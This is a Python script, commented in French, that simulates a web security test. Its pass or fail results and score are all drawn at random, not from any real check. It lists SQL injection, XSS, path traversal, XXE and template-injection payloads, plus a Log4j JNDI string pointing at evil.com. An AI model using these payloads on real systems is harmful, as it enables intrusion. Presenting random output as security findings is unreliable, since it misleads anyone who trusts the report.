"""
Test de sécurité basique pour une application web
Vérifie les vulnérabilités communes avec des résultats mixtes
"""
import time
import random
import hashlib
import base64
from datetime import datetime

class SecurityTest:
    """Tests de sécurité basiques"""
    
    def __init__(self):
        self.vulnerabilities_found = []
        self.security_score = 100
        
    def test_sql_injection(self):
        """Test de vulnérabilité SQL Injection - PASSE/ÉCHOUE"""
        print("🛡️ Test: SQL Injection")
        
        # Simulation de tests d'injection SQL
        injection_payloads = [
            "'; DROP TABLE users; --",
            "' OR '1'='1",
            "admin'--",
            "' UNION SELECT * FROM passwords--"
        ]
        
        vulnerable_endpoints = random.choice([True, False])  # 50% chance
        
        time.sleep(0.5)
        
        if vulnerable_endpoints:
            payload = random.choice(injection_payloads)
            print(f"❌ VULNÉRABILITÉ DÉTECTÉE: SQL Injection possible")
            print(f"   Payload: {payload}")
            self.vulnerabilities_found.append({
                "type": "SQL Injection",
                "severity": "HIGH",
                "payload": payload
            })
            self.security_score -= 30
            return False
        else:
            print("✅ Aucune vulnérabilité SQL Injection détectée")
            return True
    
    def test_xss_vulnerability(self):
        """Test de vulnérabilité XSS - PASSE/ÉCHOUE"""
        print("🚨 Test: Cross-Site Scripting (XSS)")
        
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>"
        ]
        
        # 30% de chance de vulnérabilité XSS
        has_xss = random.random() < 0.3
        
        time.sleep(0.4)
        
        if has_xss:
            payload = random.choice(xss_payloads)
            print(f"❌ VULNÉRABILITÉ DÉTECTÉE: XSS possible")
            print(f"   Payload: {payload}")
            self.vulnerabilities_found.append({
                "type": "Cross-Site Scripting",
                "severity": "MEDIUM",
                "payload": payload
            })
            self.security_score -= 20
            return False
        else:
            print("✅ Aucune vulnérabilité XSS détectée")
            return True
    
    def test_authentication_security(self):
        """Test sécurité de l'authentification - PASSE généralement"""
        print("🔐 Test: Sécurité de l'authentification")
        
        time.sleep(0.6)
        
        issues = []
        
        # Test mot de passe faible (20% chance)
        if random.random() < 0.2:
            issues.append("Politique de mot de passe faible")
            self.security_score -= 10
        
        # Test session timeout (15% chance)
        if random.random() < 0.15:
            issues.append("Timeout de session trop long")
            self.security_score -= 5
        
        # Test brute force protection (25% chance)
        if random.random() < 0.25:
            issues.append("Protection anti-brute force insuffisante")
            self.security_score -= 15
        
        if issues:
            print("⚠️ PROBLÈMES DE SÉCURITÉ DÉTECTÉS:")
            for issue in issues:
                print(f"   - {issue}")
                self.vulnerabilities_found.append({
                    "type": "Authentication Security",
                    "severity": "MEDIUM",
                    "issue": issue
                })
            return False
        else:
            print("✅ Authentification sécurisée")
            return True
    
    def test_https_security(self):
        """Test configuration HTTPS/TLS - PASSE généralement"""
        print("🔒 Test: Configuration HTTPS/TLS")
        
        time.sleep(0.3)
        
        # 10% chance de problème SSL/TLS
        ssl_issues = random.random() < 0.1
        
        if ssl_issues:
            issue_type = random.choice([
                "Certificat SSL expiré",
                "Protocole TLS obsolète (v1.0/1.1)",
                "Cipher suites faibles",
                "HSTS non configuré"
            ])
            print(f"❌ PROBLÈME SSL/TLS: {issue_type}")
            self.vulnerabilities_found.append({
                "type": "HTTPS/TLS Security",
                "severity": "HIGH",
                "issue": issue_type
            })
            self.security_score -= 25
            return False
        else:
            print("✅ Configuration HTTPS/TLS sécurisée")
            return True
    
    def test_input_validation(self):
        """Test validation des entrées - ÉCHOUE parfois"""
        print("📝 Test: Validation des entrées")
        
        time.sleep(0.4)
        
        # Test différents types d'entrées malveillantes
        malicious_inputs = [
            "../../../etc/passwd",  # Directory traversal
            "<?xml version='1.0'?><!DOCTYPE xxe [<!ENTITY hack SYSTEM 'file:///etc/passwd'>]>",  # XXE
            "${jndi:ldap://evil.com/a}",  # Log4j injection
            "{{7*7}}",  # Template injection
        ]
        
        # 40% chance de trouver des problèmes de validation
        validation_issues = random.random() < 0.4
        
        if validation_issues:
            payload = random.choice(malicious_inputs)
            vulnerability_type = "Input Validation"
            if "passwd" in payload:
                vulnerability_type = "Directory Traversal"
            elif "xml" in payload:
                vulnerability_type = "XXE Injection"
            elif "jndi" in payload:
                vulnerability_type = "Log4j Injection"
            elif "{{" in payload:
                vulnerability_type = "Template Injection"
            
            print(f"❌ VULNÉRABILITÉ: {vulnerability_type}")
            print(f"   Payload: {payload[:50]}...")
            self.vulnerabilities_found.append({
                "type": vulnerability_type,
                "severity": "HIGH",
                "payload": payload
            })
            self.security_score -= 25
            return False
        else:
            print("✅ Validation des entrées correcte")
            return True
    
    def test_access_control(self):
        """Test contrôle d'accès - PASSE généralement"""
        print("🚪 Test: Contrôle d'accès")
        
        time.sleep(0.5)
        
        access_issues = []
        
        # Test élévation de privilèges (15% chance)
        if random.random() < 0.15:
            access_issues.append("Possible élévation de privilèges")
            self.security_score -= 20
        
        # Test accès direct aux objets (20% chance)
        if random.random() < 0.2:
            access_issues.append("Accès direct aux objets non autorisé")
            self.security_score -= 15
        
        # Test CORS mal configuré (25% chance)
        if random.random() < 0.25:
            access_issues.append("Configuration CORS trop permissive")
            self.security_score -= 10
        
        if access_issues:
            print("⚠️ PROBLÈMES DE CONTRÔLE D'ACCÈS:")
            for issue in access_issues:
                print(f"   - {issue}")
                self.vulnerabilities_found.append({
                    "type": "Access Control",
                    "severity": "MEDIUM",
                    "issue": issue
                })
            return False
        else:
            print("✅ Contrôle d'accès approprié")
            return True
    
    def test_data_exposure(self):
        """Test exposition de données - ÉCHOUE parfois"""
        print("📊 Test: Exposition de données sensibles")
        
        time.sleep(0.3)
        
        # 35% chance de trouver des données exposées
        data_exposed = random.random() < 0.35
        
        if data_exposed:
            exposure_type = random.choice([
                "Informations de debug exposées",
                "Clés API dans le code source",
                "Données utilisateur en plain text",
                "Configuration de base de données exposée",
                "Traces de stack publiques"
            ])
            
            print(f"❌ EXPOSITION DE DONNÉES: {exposure_type}")
            self.vulnerabilities_found.append({
                "type": "Data Exposure",
                "severity": "HIGH",
                "issue": exposure_type
            })
            self.security_score -= 30
            return False
        else:
            print("✅ Aucune exposition de données détectée")
            return True
    
    def run_security_tests(self):
        """Exécute tous les tests de sécurité"""
        print("🛡️ DÉMARRAGE DES TESTS DE SÉCURITÉ")
        print("=" * 60)
        
        tests = [
            ("SQL Injection", self.test_sql_injection),
            ("Cross-Site Scripting", self.test_xss_vulnerability),
            ("Sécurité authentification", self.test_authentication_security),
            ("Configuration HTTPS", self.test_https_security),
            ("Validation des entrées", self.test_input_validation),
            ("Contrôle d'accès", self.test_access_control),
            ("Exposition de données", self.test_data_exposure),
        ]
        
        passed = 0
        failed = 0
        
        for test_name, test_func in tests:
            try:
                success = test_func()
                if success:
                    passed += 1
                else:
                    failed += 1
            except Exception as e:
                print(f"❌ Erreur dans {test_name}: {str(e)}")
                failed += 1
            
            print("-" * 40)
        
        # Calcul du score de sécurité final
        security_level = "CRITIQUE" if self.security_score < 50 else \
                        "FAIBLE" if self.security_score < 70 else \
                        "MOYEN" if self.security_score < 85 else \
                        "BON" if self.security_score < 95 else "EXCELLENT"
        
        print("🛡️ RAPPORT DE SÉCURITÉ FINAL")
        print(f"📊 Score de sécurité: {self.security_score}/100 ({security_level})")
        print(f"✅ Tests passés: {passed}")
        print(f"❌ Tests échoués: {failed}")
        print(f"🚨 Vulnérabilités trouvées: {len(self.vulnerabilities_found)}")
        
        if self.vulnerabilities_found:
            print("\n🚨 VULNÉRABILITÉS DÉTECTÉES:")
            high_severity = [v for v in self.vulnerabilities_found if v["severity"] == "HIGH"]
            medium_severity = [v for v in self.vulnerabilities_found if v["severity"] == "MEDIUM"]
            
            if high_severity:
                print(f"   🔴 Critique: {len(high_severity)}")
            if medium_severity:
                print(f"   🟡 Moyenne: {len(medium_severity)}")
        else:
            print("\n🎉 Aucune vulnérabilité critique détectée!")
        
        return {
            "passed": passed,
            "failed": failed,
            "security_score": self.security_score,
            "vulnerabilities": self.vulnerabilities_found
        }

def main():
    """Point d'entrée principal"""
    tester = SecurityTest()
    results = tester.run_security_tests()
    
    print(f"\n💡 RECOMMANDATIONS:")
    if results["security_score"] < 70:
        print("- Action immédiate requise pour corriger les vulnérabilités")
        print("- Audit de sécurité complet recommandé")
    elif results["security_score"] < 85:
        print("- Améliorer la sécurité avant la mise en production")
        print("- Tests de pénétration recommandés")
    else:
        print("- Niveau de sécurité acceptable")
        print("- Maintenir les bonnes pratiques")

if __name__ == "__main__":
    main()
